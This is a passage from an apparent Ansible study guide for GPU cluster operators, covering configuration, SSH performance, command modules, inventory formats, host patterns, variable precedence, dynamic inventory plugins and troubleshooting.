1. The file named by the **`ANSIBLE_CONFIG`** environment variable.
2. **`./ansible.cfg`** in the current working directory.
3. **`~/.ansible.cfg`** in your home directory.
4. **`/etc/ansible/ansible.cfg`**, or `/usr/local/etc/ansible/ansible.cfg` on BSD.

If the current working directory is **world-writable**, Ansible ignores `./ansible.cfg`. Without that rule, an untrusted user on a shared system could drop in a malicious `ansible.cfg`. That file might point `roles_path` or callback plugins at attacker code, and the code would run when an admin runs `ansible` in that directory. To see which settings are active, run **`ansible-config dump --only-changed`**.
</details>

<details>
<summary>5. What are the two biggest SSH performance settings in `ansible.cfg`, and why does `pipelining = True` require `Defaults !requiretty` in `sudoers`?</summary>

1. **SSH multiplexing (`ssh_args = -o ControlMaster=auto -o ControlPersist=60s`):** Ansible reuses one persistent TCP and SSH connection for all the tasks on a host. It does not perform a new TCP and SSH handshake for every task.
2. **Pipelining (`pipelining = True`):** Without pipelining, Ansible opens several SSH sessions. It creates a directory in `~/.ansible/tmp`, copies the `AnsiballZ` file over with `scp` or `sftp`, runs it, and deletes it. With pipelining, Ansible streams the Python module payload straight over the SSH session's **`stdin`** to the remote Python interpreter, in a single round-trip. Streaming over `stdin` cannot allocate a pseudo-terminal (`pty`). So `/etc/sudoers` on the target must **not** enforce `Defaults requiretty`.
</details>

<details>
<summary>6. Why do command-specific `sudoers` rules and restricted shells (`rbash`) fail with Ansible ?</summary>

When pipelining is off, or when a module needs files, Ansible creates a temporary directory with a **random name**. An example path is `~/.ansible/tmp/ansible-tmp-1710000000.12-98765/AnsiballZ_package.py`. Ansible then runs `/usr/bin/python3` on that temporary path through `sudo`. The script path changes on every task, so a traditional `sudoers` rule that allows only fixed binaries, such as `/usr/bin/apt-get` or `/bin/systemctl`, cannot match the command. Restricted shells (`rbash`) block directory and path operations, so they fail as well. Grant the dedicated automation account full `sudo`. Put `%ansible ALL=(ALL) NOPASSWD: ALL` in `/etc/sudoers.d/ansible`, and check the file with `visudo -cf`. Then enforce change control in Git and AWX/AAP.
</details>

<details>
<summary>7. How does `vagrant ssh-config` help you build an Ansible inventory for local test VMs, and how do Vagrant's `ansible` and `ansible_local` provisioners differ ?</summary>

Running `vagrant ssh-config` prints the localhost NAT port and the private key that Vagrant generates for each VM. The output shows `HostName 127.0.0.1`, `User vagrant`, `Port 2222`, and `IdentityFile .vagrant/machines/default/virtualbox/private_key`. You can map these values directly to `ansible_host=127.0.0.1`, `ansible_port=2222`, `ansible_user=vagrant`, and `ansible_private_key_file=...` in `inventory/vagrant.ini`. Alternatively, you can use `config.vm.network "private_network", ip: "192.168.33.10"`.
- **`config.vm.provision "ansible"`:** Runs `ansible-playbook` on your **host machine**, over SSH into the guest VM.
- **`config.vm.provision "ansible_local"`:** Installs Ansible **inside the guest VM** and runs `playbook.yml` locally inside the guest. This suits a host that runs Windows without WSL2.
</details>

<details>
<summary>8. How do Ansible host patterns work for unions, intersections, exclusions, globs, and regular expressions?</summary>

In `ansible <pattern>`, or in a play's `hosts:` field:
- **Union (`:` or `,`):** `gpu:login` selects every host in `gpu` **or** in `login`.
- **Intersection (`:&`):** `gpu:&rack1` selects only the hosts that are in **both** `gpu` and `rack1`.
- **Exclusion (`:!host`):** `gpu:!gpu02` selects every host in `gpu` **except** `gpu02`. Quote the pattern as `'gpu:!gpu02'` in Bash, so the exclamation mark is not expanded by shell history.
- **Wildcard (`*`):** `gpu*` matches hostnames that start with `gpu`.
- **Regex (`~`):** `~gpu0[1-4]` matches hostnames against the regular expression `gpu0[1-4]`.

Pass **`--limit <pattern>`**, or `-l`, on the command line to narrow a run further, for example to a canary host or a rack.
</details>

<details>
<summary>9. What does `ansible all -m ansible.builtin.ping` actually test (and why is it not ICMP `ping`)?</summary>

Despite its name, `ansible.builtin.ping` does **not** send ICMP Echo Request packets. It logs into the target host over **SSH** as the configured `remote_user`. Then it finds a usable **Python interpreter** (`/usr/bin/python3`) on the target, runs the `ping` module, and returns `{"changed": false, "ping": "pong"}`. A successful reply proves two things. SSH authentication works end to end, and the target is ready to run Python.
</details>

<details>
<summary>10. Compare the four command-execution modules: `command`, `shell`, `raw`, and `script`.</summary>

1. **`ansible.builtin.command`** is the default `-m` module when you omit it. It runs the binary directly with `execve`, without a shell. Environment variables such as `$HOME`, and shell operators such as `|`, `>`, `<`, `;`, `&`, and `*`, are not expanded. That makes it immune to shell injection.
2. **`ansible.builtin.shell`** runs the command string through `/bin/sh -c`. That enables pipes, such as `dmesg | grep -i xid | tail -5`, as well as redirects and globs. Always quote variables with `{{ var | quote }}`.
3. **`ansible.builtin.raw`** sends the command straight over SSH. It does not upload a Python wrapper, and it does not need Python on the target. You use it to bootstrap `/usr/bin/python3` on minimal OS images or appliances.
4. **`ansible.builtin.script`** copies a local script from the control node to the target, and then runs it there.
</details>

<details>
<summary>11. Why is `ansible.builtin.file` (or `package` / `service`) preferred over `command` / `shell`, and how do you make `command` idempotent when no module exists?</summary>

Declarative modules such as `file`, `package`, and `service` check the current state first. They change something only when a change is needed. They report an accurate `ok` or `changed` status, and they support `--check` and `--diff`. A `file` task looks like this: `path: /etc/skel/.ssh, mode: '0700', owner: root, group: root, state: directory`. That one task replaces `mkdir -p` followed by `chown` and `chmod`. By contrast, `command` and `shell` run blindly on every play, and they always report `CHANGED`.

When you cannot avoid `command` or `shell`, you have two tools:
- Pass **`creates: /path/to/artifact`** to skip the command if that path already exists. Or pass **`removes: /path/to/file`** to skip it if the path does not exist.
- For read-only inspection commands such as `nvidia-smi -L` and `uptime`, set **`changed_when: false`** and **`check_mode: false`**. You can also set `failed_when:` to customize error detection.
</details>

<details>
<summary>12. What do `--check` and `--diff` do, and when can `--check` give a false result?</summary>

- **`--check` (check mode, or dry run):** Simulates a playbook run without changing the target hosts. Modules that support check mode inspect the host and report whether they *would* return `ok` or `changed`.
- **`--diff`:** Prints a unified diff, with `--- before` and `+++ after`, for file or template changes made by `template`, `copy`, or `lineinfile`.
- **Limitation of `--check`:** Suppose Task 2 depends on something Task 1 does. For example, Task 1 installs a package that creates a user or a binary, and Task 2 changes a file's owner to that user or runs that binary. In `--check` mode, Task 1 does not really install the package, so Task 2 may fail even though a real run would succeed. Also, `command` and `shell` tasks are skipped in `--check` mode unless you set `check_mode: false`.
</details>

<details>
<summary>13. What are Ansible "facts", which module collects them, and how do you speed up fact gathering on a 500-node GPU cluster?</summary>

**Facts** are structured properties of a host: its hardware, OS, network, and filesystems. They include `ansible_facts['distribution']`, `ansible_kernel`, `ansible_processor_vcpus`, `ansible_default_ipv4`, and mounts. The implicit **`ansible.builtin.setup`** task collects them automatically at the start of each play. On a 500-node cluster, full fact gathering can take 10–30 seconds per play. You can speed it up in three ways:
1. Set **`gathering = smart`**, and set **`fact_caching = jsonfile`** (or `redis`) with `fact_caching_timeout = 3600` in `ansible.cfg`.
2. Limit collection to the subsets you need, for example `gather_subset: ["!all", "!min", "network", "hardware"]`.
3. Set **`gather_facts: false`** on plays that do not reference `ansible_facts`.
</details>

<details>
<summary>14. How do Asynchronous Ad-Hoc Commands (`-B` and `-P`) work for long-running fleet tasks?</summary>

Suppose you run a long job across a fleet, such as a 20-minute `dcgmi diag -r 3` run or a firmware flash. It might outlast SSH idle timeouts. To avoid that, pass **`-B <timeout_seconds> -P <poll_interval_seconds>`**. For example: `ansible gpu -B 3600 -P 15 -m command -a "long-job.sh"`. Ansible forks the task in the background on each target host, with a 3,600-second deadline. It reconnects every 15 seconds to poll the job status. With `-P 0`, Ansible launches the job and moves on, returning a `jid` that you can check later with the `async_status` module.
</details>

<details>
<summary>15. How does `ansible.builtin.reboot` work on a GPU node, and why must you combine it with `--limit` or `serial`?</summary>

`ansible gpu -m ansible.builtin.reboot -b --limit gpu02` reboots `gpu02` gracefully. It waits for the SSH port to go down, then polls until SSH comes back up. It runs a test command, `whoami`, and then marks the task complete. Without `--limit` or `serial:` in a playbook, running `reboot` against `gpu` would **reboot every GPU node in the cluster at the same time**. So always drain the node from Slurm or Kubernetes first. Then scope the reboot with `--limit`, or with rolling `serial` batches.
</details>

<details>
<summary>16. Compare `ansible.builtin.copy` and `ansible.builtin.fetch` for moving files between the control node and target hosts.</summary>

- **`ansible.builtin.copy`** pushes a file from the control node to target hosts. For example: `src=./motd dest=/etc/motd owner=root group=root mode=0644`. It compares SHA-1 checksums first, so it transfers the file only when the content or the permissions differ.
- **`ansible.builtin.fetch`** pulls a file from each target host back to the control node. For example: `src=/var/log/slurm/slurmd.log dest=./logs/ flat=no`. It namespaces each download under `./logs/<inventory_hostname>/var/log/slurm/slurmd.log`, so files from 100 hosts never overwrite one another.
</details>

<details>
<summary>17. Interpret the seven counters in an Ansible `PLAY RECAP` line (`ok`, `changed`, `unreachable`, `failed`, `skipped`, `rescued`, `ignored`).</summary>

- **`ok`:** Tasks that succeeded. This includes tasks that changed nothing and tasks that changed something.
- **`changed`:** Tasks that changed state on the target host. `changed=0` on a second run proves idempotency.
- **`unreachable`:** The host could not be contacted over SSH or WinRM. Ansible removes it from the remaining tasks in the play.
- **`failed`:** A task returned a non-zero exit code, and no `rescue` or `ignore_errors` handled the failure.
- **`skipped`:** Ansible bypassed the task because its `when:` condition evaluated to `false`.
- **`rescued`:** A task inside a `block:` failed, and a `rescue:` section caught and recovered it.
- **`ignored`:** The task failed, but `ignore_errors: true` was set.
</details>

<details>
<summary>18. How do you configure Ansible to reach private GPU cluster nodes through an SSH Bastion / Jump Host?</summary>

Set `ProxyJump` in group variables, in `group_vars/cluster.yml` or `[cluster:vars]`:
`ansible_ssh_common_args: '-o ProxyJump=automation@bastion.example.com'`

You can also define `Host 10.0.10.*` with `ProxyJump bastion.example.com` in `~/.ssh/config`. Ansible's OpenSSH connection plugin honors that automatically. Enable SSH agent forwarding only when targets must authenticate outward using your key. You can turn it on with `-o ForwardAgent=yes`, or with `config.ssh.forward_agent = true` in Vagrant.
</details>

<details>
<summary>19. Why is the Ansible Control Node a "Crown Jewel" security asset, and how do you prevent tasks from leaking secrets into logs?</summary>

The control node holds SSH private keys and passwordless `sudo` access on every server in the fleet. If someone compromises the control node, they compromise the whole cluster. Harden it with MFA, dedicated automation users, SSH certificates or `known_hosts` verification, with `host_key_checking = True`, and AWX/AAP credential stores. On any task that handles passwords, tokens, or private keys, set **`no_log: true`**. Ansible then suppresses module arguments and return payloads from stdout, callback logs, and the target's `/var/log/syslog`.
</details>

<details>
<summary>20. How do you debug an Ansible SSH connection failure vs. a module execution failure (`-v` through `-vvvv` and `ANSIBLE_KEEP_REMOTE_FILES=1`)?</summary>

- **`-v`** shows task return values, such as `stdout`, `stderr`, and `msg`.
- **`-vv`** shows the task's input arguments, and where the configuration and handlers are located.
- **`-vvv`** shows detailed SSH connection setup and temporary paths.
- **`-vvvv`** passes `-vvv` to the underlying `ssh` binary. That prints the full SSH key negotiation, the `ProxyJump` hops, and the `sudo` prompts.
- **`ANSIBLE_KEEP_REMOTE_FILES=1`** tells Ansible not to delete the `~/.ansible/tmp/ansible-tmp-.../AnsiballZ_*.py` script on the target. You can then log in and run `python3 AnsiballZ_*.py explode` to inspect the exact Python code on the remote machine.
</details>

## 4.5 Ansible inventory: hosts, groups, dynamic inventory and variables

### 1. Inventory formats

You inherit a repository whose hosts file is in INI format, and a colleague's branch adds a second inventory in YAML. Ansible reads both and merges them, but the two formats follow slightly different rules. This section puts them side by side, so you can read either one without guessing what it means. Once you can read both, the merged result stops being a surprise.

Ansible reads its inventory in a few formats. INI is a flat list of hosts with bracketed group names. The example below shows a small GPU fleet written that way.

#### INI

```ini
# inventories/prod/hosts.ini
mgmt01 ansible_host=10.1.0.2

[login]
login01 ansible_host=10.1.1.5

[gpu_h100]
gpu[001:032] ansible_user=automation              # range: gpu001 ... gpu032
gpu033 gpu_count=4                                # a node with a different build

[gpu_a100]
dgx-a100-[01:08].mgmt.example.com

[gpu:children]                                    # group of groups
gpu_h100
gpu_a100

[slurm_controller]
slurmctl01

[cluster:children]
login
gpu
slurm_controller

[gpu:vars]                                        # group variables inline
nvidia_driver_branch=550
ansible_python_interpreter=/usr/bin/python3
```

Read each INI host line as one row in a spreadsheet. The first word is the row's name, and every `key=value` pair after it is a column for that row. The section headers in square brackets start a new table, and the group name tells Ansible which hosts belong to it.

The INI format has a few quirks you will hit early. Values on host lines are parsed as Python literals, loosely, so a string with spaces needs quotes. Because each value is read on its own, one host line can hold a number and a piece of text side by side, and a quoted value keeps its spaces. `[group:children]` and `[group:vars]` are special suffixes. Ranges support letters, as in `[a:f]`, as well as zero-padded numbers. A host can also appear in several groups.

#### YAML

```yaml
# inventories/prod/hosts.yml
all:
  vars:
    ansible_user: automation
    ansible_python_interpreter: /usr/bin/python3
  children:
    login:
      hosts:
        login01: { ansible_host: 10.1.1.5 }
    gpu:
      vars:
        nvidia_driver_branch: 550
      children:
        gpu_h100:
          hosts:
            gpu001: { ansible_host: 10.1.10.1, rack: r01 }
            gpu002: { ansible_host: 10.1.10.2, rack: r01 }
        gpu_a100:
          hosts:
            dgx-a100-01: { ansible_host: 10.1.20.1, rack: r09 }
    slurm_controller:
      hosts:
        slurmctl01:
```

Look at the YAML example as a tree. The `all` key is the trunk, and each `children` key opens a branch. The `gpu` branch holds its own `vars`, which apply to everything beneath it, and two child branches for the two GPU models. Each leaf is a host, and the braces on a host line hold that host's own values. Reading the tree from the top shows you which settings a host inherits before you read any host line.

Choose YAML when your variables are structured, such as lists and dicts stored on a host, or when a generator writes the file. Choose INI for a small, static fleet, since it is quicker to type. Many teams keep only **hosts and group membership** in the inventory file. They put the variables in `group_vars` and `host_vars` directories instead.

#### Special groups, names and connection variables

`all` contains every host. `ungrouped` contains the hosts that belong to no other group. `localhost` is implicit, with the connection `local`, and it is not part of `all` unless you define it explicitly.

Give each host a stable logical name, and put its network address in `ansible_host`. The name in the inventory, `inventory_hostname`, can differ from that address. The trap appears when several machines share one address. A lab with three local Vagrant VMs shows this trap. The first is `vagrant1` on port `2222`, the second is `vagrant2` on port `2200`, and the third is `vagrant3` on port `2201`. If you list `127.0.0.1:2222`, `127.0.0.1:2200` and `127.0.0.1:2201` without aliases, Ansible uses the hostname `127.0.0.1` as the unique dictionary key for the host. All three lines then overwrite the same entry. As a result, `ansible vagrant -m ping` pings only one machine, `127.0.0.1` on port `2201`. The file looks full of hosts, yet only one entry survives. Count the lines that `--list-hosts` prints for the group. A count smaller than the number of machines you started is the first sign of this trap.

Give each VM its own alias to fix this. You can write `vagrant1 ansible_port=2222`, `vagrant2 ansible_port=2200` and `vagrant3 ansible_port=2201` with `[vagrant:vars] ansible_host=127.0.0.1`. You can also define `Host vagrant*` in `~/.ssh/config`. Either way, Ansible tracks all three hosts separately.

Think of a pet as a server you name and nurse back to health by hand, and of cattle as a herd where each member is numbered and replaceable. A GPU fleet is cattle. Nobody names node 17, and a failed node gets swapped for a spare with the next number. Ranges come from the pets-versus-cattle idea in *Ansible: Up and Running*, chapter 4. You name pets one at a time, such as `frankfurt.example.com` and `helsinki.example.com`. A scale-out fleet works better with numbered or alphabetic ranges, such as `web[01:20].example.com`, `web-[a:t].example.com` and `gpu[001:032]`. The leading zeros in `[001:032]` are kept automatically, so the range gives you `gpu001` through `gpu032`.

Think of each connection variable as one line on a delivery slip. The slip tells the courier where to go, who signs for the parcel and which door to use. Behavioral connection variables tell Ansible how to reach each host. The ones you will set most often are `ansible_host`, `ansible_port`, `ansible_user` and `ansible_connection`. The last one takes values such as `ssh`, `local`, `docker`, `winrm`, `network_cli`, `httpapi` and `kubectl`. Others cover the key file (`ansible_ssh_private_key_file`), a jump host (`ansible_ssh_common_args` for ProxyJump), privilege escalation (`ansible_become`, `ansible_become_method`, `ansible_become_user`) and the remote Python (`ansible_python_interpreter`).

Ansible assumes Bourne shell syntax (`/bin/sh`) by default. If the remote user's login shell is `csh` or `fish`, set `ansible_shell_type=csh` or `ansible_shell_type=fish`. Ansible then formats environment-variable exports and command wrappers for that shell. Keep passwords in Vault or a secrets lookup, never in plaintext inventory.

Name groups with letters, digits and underscores, because hyphens produce warnings. The reason is that a group name becomes part of a variable name, and a hyphen reads like a minus sign in an expression. Avoid group names that collide with variables or keywords, since a group called `gpu` next to a variable called `gpu` makes every later reference harder to read.

Before you trust the inventory, look at what Ansible built. These commands show the group tree, the merged variables and the hosts that a pattern matches.

```bash
ansible-inventory -i inventories/prod --graph          # tree of groups/hosts
ansible-inventory -i inventories/prod --graph --vars   # include variables
ansible-inventory -i inventories/prod --host gpu001    # fully merged variables for one host
ansible-inventory -i inventories/prod --list --yaml    # whole inventory as data
ansible gpu_h100 -i inventories/prod --list-hosts      # who would a pattern match
```

Run `--graph` first to check the shape, then `--host` to see the final variables for one machine. The graph answers the question "where did this host land?", and it prints the tree without any variable values, so it stays short. The `--host` output answers the next question, "what value does this host end up with?", and it shows the result after every layer has been merged. The `--list --yaml` command is the one to save for a review, because it dumps the whole inventory as data that a diff tool can compare.

### 2. Host patterns

An engineer needs to restart the Slurm daemon on every GPU node except the one under repair. Typing the names by hand invites a typo, and a missed node is hard to notice. A host pattern expresses the same selection in one short string. It is also checked against the inventory before anything runs, so you can see the matched hosts first.

Suppose you want to target only the GPU hosts in rack r01. A host pattern lets you say that in one short string. Think of a pattern as a filter on a contact list. The simplest filter is a group name, which returns everyone in that group. The rest of the table adds operators on top. A colon joins two selections, an `&` keeps only what two selections share, and a `!` removes a group from the result. Each row shows one operator, and you can combine them in a single string.

| Pattern | Meaning |
|---|---|
| `all` or `*` | Every host |
| `gpu` | Group |
| `gpu:login` | Union |
| `gpu:&rack_r01` | Intersection |
| `gpu:!gpu_a100` | Exclusion |
| `gpu00*` | Wildcard |
| `~gpu0(0[1-9]\|1[0-6])` | Regex |
| `gpu[0:2]` | Group subscript (first three hosts) |
| `gpu001,gpu002` | Explicit list (commas or colons) |
| `@retry.txt` | Hosts listed in a file |

Picture a driver rollout over the whole GPU group. The `hosts: gpu` line sets the widest scope, and the operator then types `--limit gpu_h100` to shrink that scope to one hardware family for a first pass. The `--limit` option (or `-l`) adds one more pattern on top of the play's `hosts:` line, so it narrows what the play touches. It never widens the play, so a host outside the play's `hosts:` line stays out of the run even when `--limit` names it. After a partial failure, `ansible-playbook --limit @failed_hosts.txt` reruns only the failed hosts. That works only if you enabled retry files or captured the failures. The `order` key on a play controls processing order, with the values `sorted`, `reverse_sorted`, `reverse_inventory` or `shuffle`. Shuffle spreads risk and load.

Before a rolling change, decide the order and make sure failures are captured, so a rerun can target them. Think of the failure list as the sign-in sheet for a workshop. If you did not collect the sheet, you have no way to tell who attended, and the rerun has to start from the full roster again. Choose the order on purpose as well. `sorted` gives the same sequence every time, which makes a log easy to compare with the last run. `shuffle` spreads the risk, so one bad rack does not always come first.

### 3. Variables: group_vars, host_vars, and layout

A new cluster needs a different NTP server than the old one. If that value lives inside a playbook, every change means editing code, and two clusters drift apart. Variables kept in inventory files let one playbook serve both clusters. Each cluster's values sit next to its hosts, where a reviewer can see them.

Think of the inventory directory as a folder for one building. The hosts file is the floor plan, and `group_vars` and `host_vars` are the room labels and fittings. A single room label can serve every room on a floor, and a fitting placed in one room affects only that room. Variables live beside the inventory, in `group_vars` and `host_vars` directories. The tree below keeps production and staging apart, and each one has its own variable tree.

```text
inventories/
├── prod/
│   ├── hosts.yml
│   ├── group_vars/
│   │   ├── all/
│   │   │   ├── main.yml            # non-secret defaults for all hosts in prod
│   │   │   └── vault.yml           # encrypted secrets (4.12)
│   │   ├── gpu/
│   │   │   └── main.yml            # driver, CUDA, NCCL defaults
│   │   ├── gpu_h100.yml            # single-file form also works
│   │   └── slurm_controller.yml
│   └── host_vars/
│       └── gpu033.yml              # one-off exceptions
├── staging/
│   ├── hosts.yml
│   └── group_vars/ ...
└── shared_vars/                    # optional; load with vars_files or include_vars
```

Ansible looks for `group_vars/` and `host_vars/` next to the inventory file or directory, and next to the playbook. Each entry can be a single `name.yml` file or a directory `name/` that holds several files. Those files merge in alphabetical order, so `main.yml` and `vault.yml` can sit side by side.

Picture a staging run that accidentally sends a production NCCL setting to a test cluster. The fix starts with the directory layout, because each environment has its own tree and a run can only read the one it points at. Give each environment its own inventory directory, such as `prod`, `staging` or `lab`, with its own variable tree. Select one with `-i inventories/prod`. Never use separate Git branches for environments, as chapter 4.1 covers.

Keep each variable close to the group that owns it, the way a label belongs on the shelf it describes. Hardware traits belong on hardware groups, role settings on role groups and cluster-wide settings on `all`. A reader then asks one question, "which group owns this?", and the answer tells them where the value lives. Avoid host-level overrides except for true exceptions. Every `host_vars` entry makes that host a snowflake, a one-off that nobody else shares.

Prefix each variable with its role, such as `nvidia_driver_branch` or `slurm_cluster_name`. Picture a generic name such as `version` that a Slurm role and a driver role both set. When a host belongs to both, one value silently wins, and the other role breaks without a clear message. The prefix tells you which role owns the name, so the collision is visible in the file. It also makes precedence easier to debug.

Keep secrets in encrypted files or an external secret store (see 4.12). Refer to them from plain variables by name, such as `slurm_db_password: "{{ vault_slurm_db_password }}"`. The plain file then holds only a pointer, so a reader can see that a password exists and where it comes from, without seeing its value. A grep then shows where each secret is used, which makes rotation a search instead of a guess.

To check the merged result, run `ansible-inventory --host`. Inside a play, `debug: var=hostvars[inventory_hostname]` shows the same data. Use the first command from your workstation before a run, and use the second when you are already inside a play and want to see what the current host sees at that point in time.

#### Variable precedence (summary)

Think of precedence as a stack of transparent sheets. Where the top sheet has writing, you read that value. Where it is blank, the sheet below shows through. A variable in a more specific place is written on a higher sheet, so it overrides the general value underneath. The list below is the stack, from the bottom sheet to the top.

Picture a driver branch that you set to `550` in a group, then find an older value in a job. Before you can say which value is right, you need the rule. Ansible has about 22 precedence levels, which is more than anyone should keep in their head. The practical order, from lowest to highest, is this:

1. Command-line values such as `-u` (not `-e`), and role defaults in `roles/x/defaults/main.yml`, which are designed to be overridden.
2. Group variables from an inventory file or script, `group_vars/all` and `group_vars/<group>`. Parent groups come before child groups. Groups at the same level sort alphabetically, and then by `ansible_group_priority`.
3. `host_vars` next to the inventory or playbook, and inventory host variables.
4. Host facts, along with `set_fact` and registered variables. Facts rank among play-level variables.
5. Play `vars`, `vars_files`, `vars_prompt` and role `vars/`. These rank above inventory, so keep overridable settings out of role `vars/`.
6. Block and task `vars`, `include_vars`, `set_fact`, registered variables and role parameters.
7. Extra vars passed with `-e` always win.

Here is how the stack plays out in a real run. Suppose a role default sets an older driver branch, and the `gpu_h100` group sets `550`. A `host_vars` file for one node sets nothing. That node gets `550`, because the group layer sits above the role default. Now add `-e nvidia_driver_branch` with a newer value on the command line. Every host gets that newer value, because extra vars sit at the top of the stack.

In practice, the order gives you a simple rule. Put defaults in role `defaults/`, environment values in `group_vars` and per-host exceptions in `host_vars`. Save `-e` for one-off overrides and CI parameters. A variable defined in two sibling groups is a conflict, and group order decides the winner. Set `ansible_group_priority` or restructure the groups to remove that guesswork.

Dictionaries deserve their own warning, because they behave differently from single values. Picture a base NCCL config with three keys, and a host override with one key. The override does not add to the base. It takes the whole place of the base dictionary, so two of the three keys disappear. By default, dictionaries are replaced across layers, not merged. You could set `hash_behaviour = merge`, but that is discouraged because it has global side effects. Use the `combine` filter explicitly instead: `{{ base_cfg | combine(env_cfg, recursive=True) }}`.

The diagram below shows the same order.

Decide which group owns each variable before you write it. A quick test helps. Ask whether the value would still be true if the host were moved to a different rack, and if the answer is no, the value belongs on a rack group or a host, not on a hardware group.

### 5. Dynamic inventory

Think of a static inventory file as a printed phone directory. It is accurate on the day it was printed, and every change after that makes it a little less useful. Nodes come and go with autoscaling and repair cycles. A static list of hosts can be stale within a day. A dynamic inventory asks the cloud, or a source of truth, for the current list every time you run. The list is then always as fresh as the system that owns it, and the work moves from keeping a file correct to keeping the source correct.

Static files go stale. Inventory plugins avoid that by building the inventory from an authoritative source at run time. Picture a plugin as a clerk who looks up the current roster each time you ask, instead of reading from a copy in your drawer. The config file tells the clerk which system to ask and which records to keep. You point Ansible at a small YAML config file, and the file name must end with the plugin's required suffix. The first file below configures the GCP plugin, and the second configures the AWS plugin.

```yaml
# inventories/gcp/gcp.gcp_compute.yml
plugin: google.cloud.gcp_compute
projects: [my-ai-project]
zones: [us-central1-a, us-central1-b]
auth_kind: application                   # use ADC / workload identity, not key files
filters:
  - labels.env = prod
  - status = RUNNING
hostnames: [name]
compose:
  ansible_host: networkInterfaces[0].networkIP
keyed_groups:
  - key: labels.role                     # creates groups role_gpu, role_login ...
    prefix: role
  - key: zone
    prefix: zone
groups:
  gpu_a3: "machineType.endswith('a3-highgpu-8g')"
```

```yaml
# aws_ec2.yml
plugin: amazon.aws.aws_ec2
regions: [us-east-1]
filters: { instance-state-name: running, "tag:Env": prod }
keyed_groups:
  - { key: tags.Role, prefix: role }
  - { key: instance_type, prefix: type }
compose:
  ansible_host: private_ip_address
```

The plugin list can look long, so group it by purpose. Some plugins read a cloud provider, some read a container platform, and some build groups from data you already have. `ansible.builtin.constructed` is the last kind, and it needs no cloud account at all. Other plugins you will meet include `kubernetes.core.k8s` for pods and nodes, `community.docker.docker_containers`, and `ansible.builtin.constructed`, which derives groups and variables from the variables of existing hosts. You will also find `ansible.builtin.yaml`, `ansible.builtin.ini`, `ansible.builtin.script`, `ansible.builtin.host_list` and `ansible.builtin.auto`. For NetBox as your source of truth, use `netbox.netbox.nb_inventory`, which reads sites, racks, roles, tags and custom fields. Other plugins cover VMware, Azure, OpenStack, Terraform state (`cloud.terraform.terraform_state`) and Foreman. Run `ansible-doc -t inventory -l` to list what your installation provides.

Five plugin settings matter most, and the table lists them. Read the GCP example above with the table in mind. `filters` narrows the query on the server side, `keyed_groups` and `groups` turn the returned attributes into groups, and `compose` sets `ansible_host` from the network interface. The table is a lookup, so return to it whenever a config file needs one of these five jobs done.

| Setting | What it does |
|---|---|
| `keyed_groups` | Builds groups from attributes such as tags, labels, zone or instance type |
| `groups` | Builds groups from Jinja conditions |
| `compose` | Computes variables, including `ansible_host` |
| `filters` | Makes the server return fewer items, which keeps large queries fast |
| `cache` | Keeps API responses on disk, so repeated commands do not call the API each time |

To turn caching on, set `cache: true`, `cache_plugin: jsonfile` and `cache_timeout: 300`.

You can combine sources. Picture a cluster that runs most of its GPUs on premises and rents extra capacity from a cloud during peaks. `-i inventories/prod` can point at a directory that mixes static files and plugin configs, and Ansible merges them into one list the playbooks can target. A common pattern pairs a static inventory for on-prem hardware with a cloud plugin for burst capacity. A `constructed` plugin can then derive uniform groups, such as `gpu` and `login`, whatever the source. For authentication, use workload identity, instance profiles or environment credentials. Keep plugin configs free of secrets.

### 7. Debugging inventory and variable problems

Picture a playbook that reports the NCCL setting it expects, while the task output shows a different one. You have checked the group file twice, and it looks right. Before you touch anything else, you need a method. A variable shows the value you expected in the playbook, but a task uses another value. The cause is almost always precedence. A variable set in a more specific place overrides the one you were reading. The steps below show you how to find which layer won, and they start with the cheapest check.

When an inventory goes wrong, the usual symptom is a playbook that runs against the wrong hosts or uses the wrong value. Find the symptom in the left column, then run the check beside it.

| Symptom | Likely cause | Check |
|---|---|---|
| "no hosts matched" | Pattern typo, empty group, wrong inventory path, `--limit` too narrow | `--list-hosts`, `ansible-inventory --graph` |
| Variable has the wrong value | Precedence: role `vars/` or `-e` overrides; sibling groups conflict | `ansible-inventory --host`, `debug: var=...`, `-vvv`; search all layers with `grep -r` |
| Variable undefined for some hosts | Defined on a group the host isn't in, loaded from adjacent dir of wrong inventory | `--graph --vars`, check `group_vars` placement beside the inventory in use |
| `group_vars` ignored | File not next to inventory/playbook, wrong name (`gpu.yaml` vs group `gpu-nodes`), invalid group name chars | Name must match group exactly |
| Dict overrides lose keys | Dicts replaced not merged | Use `combine(recursive=True)` |
| Dynamic inventory slow | No `_meta`, no cache, large unfiltered queries | Add cache, filters, `_meta` |
| Plugin not used | Config filename doesn't end with required suffix; plugin not enabled in `ansible.cfg` (`enable_plugins`) | `ansible-inventory -vvv`, `ansible-doc -t inventory <name>` |
| Wrong host connection | `ansible_host` missing/incorrect; bastion args | `ansible -m debug -a var=ansible_host`, `-vvvv` |

Start with `ansible-inventory`, since it shows the same merged view that Ansible uses. Then work through the symptoms that match what you see. Think of the table as a symptom checker. Each row starts from what you observe, and the middle column names the usual cause, so the check in the last column is the next thing to run.

When a variable has the wrong value, check each precedence layer in order before you edit anything. Work from the bottom of the stack upward. Find the lowest layer that holds the value you expected, then look at each layer above it until you find the one that replaced it. That layer is the one to change, and editing any other layer changes nothing.

### 9. Common mistakes

Inventory mistakes are quiet. A host is missing from the list, so a change skips it, and the run still reports success. Picture a green dashboard after a rollout, and one rack that never received the new driver. Nothing failed, because nothing was asked to run there. The habit that prevents this is to count the hosts that a run targets before you start it. Read this list with one question in mind: which host did this miss?

Most inventory trouble comes from a few habits. Here is the shortlist.

- A giant flat inventory repeats the same variables on every host, so `host_vars` sprawls.
- Variables placed in role `vars/` are hard to override, and people reach for `-e` to patch precedence problems.
- Plaintext secrets in inventory files, or `ansible_password` in vars, leak to everyone who can read the repository.
- A branch per environment, instead of an inventory directory per environment, lets environments drift apart.
- Static inventories that nobody updates after RMAs and expansions go stale, and a dynamic inventory with no cache hammers the API.

A few smaller errors recur as well. Group names with hyphens or spaces cause warnings, and so do names that collide with variables. Some people expect `localhost` to be part of `all`, but it is implicit and is not. Dictionaries replace rather than merge across layers, which surprises almost everyone once. Without validation of required host data, a playbook can fail halfway across the fleet.

Each item on the list is a habit you can check on a single afternoon. Read the list once, then walk through your own inventory and look for each item. Check your inventory against this list before the first fleet-wide change.

### 10. Interview angles

Interviewers ask inventory questions to find out whether you have run a real fleet. Strong answers name the layout, the precedence rules and the failure modes, not only the syntax.

Use these questions to check how well you can explain the chapter out loud.

- "How do you structure inventory for multiple environments and a few thousand GPU nodes?"
- "Explain Ansible variable precedence. Where would you put defaults, environment config, per-host overrides and secrets?"
